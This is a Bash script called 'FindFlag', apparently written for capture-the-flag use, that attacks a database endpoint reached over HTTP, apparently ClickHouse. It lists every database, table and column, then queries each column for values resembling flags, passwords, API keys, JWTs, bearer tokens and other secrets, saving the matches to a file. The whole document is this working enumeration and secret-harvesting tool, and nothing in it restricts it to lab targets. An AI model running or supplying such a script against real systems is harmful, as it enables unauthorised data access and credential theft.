#!/usr/bin/env bash

VERSION="v1.0.4"
AUTHOR="amanseczx"

RED='\033[1;31m'
GREEN='\033[1;32m'
YELLOW='\033[1;33m'
BLUE='\033[1;34m'
CYAN='\033[1;36m'
NC='\033[0m'

FOUND_FILE="/tmp/findflag_results.txt"
> "$FOUND_FILE"

banner() {
echo -e "${CYAN}"
echo "  ______ _           _ ______ _             "
echo " |  ____(_)         | |  ____| |            "
echo " | |__   _ _ __   __| | |__  | | __ _  __ _ "
echo " |  __| | | '_ \ / _\` |  __| | |/ _\` |/ _\` |"
echo " | |    | | | | | (_| | |    | | (_| | (_| |"
echo " |_|    |_|_| |_|\__,_|_|    |_|\__,_|\__, |"
echo "                                      __/ |"
echo "                                     |___/ "
echo -e "${NC}"
echo -e "${YELLOW} Version: $VERSION | Author: $AUTHOR${NC}"
echo
}

query() {
  curl -s --max-time 25 --data-binary "$1 FORMAT TSV" "$TARGET" 2>/dev/null
}

highlight() {
  GREP_COLORS='ms=1;31' grep -Eai --color=always \
  "flag|flg|ctf|secret|token|key|pass|password|credential|admin|api|jwt|bearer|\{[^}]+\}|$"
}

print_table() {
  echo "$1" | column -t -s $'\t' | highlight
}

banner
read -p "Enter Target URL: " TARGET

TARGET="${TARGET%%/play*}"
TARGET="${TARGET%/}"

echo
echo -e "${GREEN}[+] Target:${NC} $TARGET"
echo

echo -e "${BLUE}========== DATABASES ==========${NC}"
DATABASES=$(query "SHOW DATABASES")
print_table "$DATABASES"

for DB in $DATABASES; do
  [[ "$DB" == "system" || "$DB" == "information_schema" || "$DB" == "INFORMATION_SCHEMA" ]] && continue

  echo
  echo -e "${YELLOW}========== DATABASE: $DB ==========${NC}"

  TABLES=$(query "SHOW TABLES FROM \`$DB\`")

  if [[ -z "$TABLES" ]]; then
    echo -e "${RED}No tables found${NC}"
    continue
  fi

  echo -e "${GREEN}Tables:${NC}"
  echo "$TABLES" | nl -w2 -s'. '

  for TABLE in $TABLES; do
    echo
    echo -e "${CYAN}---- Table: $DB.$TABLE ----${NC}"

    echo -e "${GREEN}Columns:${NC}"
    COLUMNS_DATA=$(query "DESCRIBE TABLE \`$DB\`.\`$TABLE\`")
    print_table "$COLUMNS_DATA"

    COLUMNS=$(query "SELECT name FROM system.columns WHERE database='$DB' AND table='$TABLE'")

    echo -e "${GREEN}Searching sensitive values...${NC}"

    for COL in $COLUMNS; do
      RESULT=$(curl -s --max-time 25 --data-binary "
SELECT \`$COL\`
FROM \`$DB\`.\`$TABLE\`
WHERE lower(toString(\`$COL\`)) LIKE '%flag%'
   OR lower(toString(\`$COL\`)) LIKE '%flg%'
   OR lower(toString(\`$COL\`)) LIKE '%ctf%'
   OR lower(toString(\`$COL\`)) LIKE '%secret%'
   OR lower(toString(\`$COL\`)) LIKE '%token%'
   OR lower(toString(\`$COL\`)) LIKE '%key%'
   OR lower(toString(\`$COL\`)) LIKE '%pass%'
   OR lower(toString(\`$COL\`)) LIKE '%admin%'
   OR lower(toString(\`$COL\`)) LIKE '%api%'
   OR lower(toString(\`$COL\`)) LIKE '%jwt%'
   OR lower(toString(\`$COL\`)) LIKE '%bearer%'
   OR toString(\`$COL\`) LIKE '%{%'
LIMIT 20 FORMAT TSV
" "$TARGET" 2>/dev/null)

      if [[ -n "$RESULT" ]]; then
        echo
        echo -e "${RED}[!] Possible flag/sensitive data found${NC}"
        echo -e "${YELLOW}Database:${NC} $DB"
        echo -e "${YELLOW}Table   :${NC} $TABLE"
        echo -e "${YELLOW}Column  :${NC} $COL"
        echo "$RESULT" | highlight
        echo "$RESULT" >> "$FOUND_FILE"
      fi
    done
  done
done

echo
echo -e "${BLUE}========== FINAL POSSIBLE FLAGS ==========${NC}"

if [[ -s "$FOUND_FILE" ]]; then
  sort -u "$FOUND_FILE" | while read -r FLAG; do
    echo -e "${GREEN}Flag = ${YELLOW}$FLAG${NC}"
  done
else
  echo -e "${RED}No possible flag found.${NC}"
fi

echo
echo -e "${GREEN}[+] Scan Completed.${NC}"
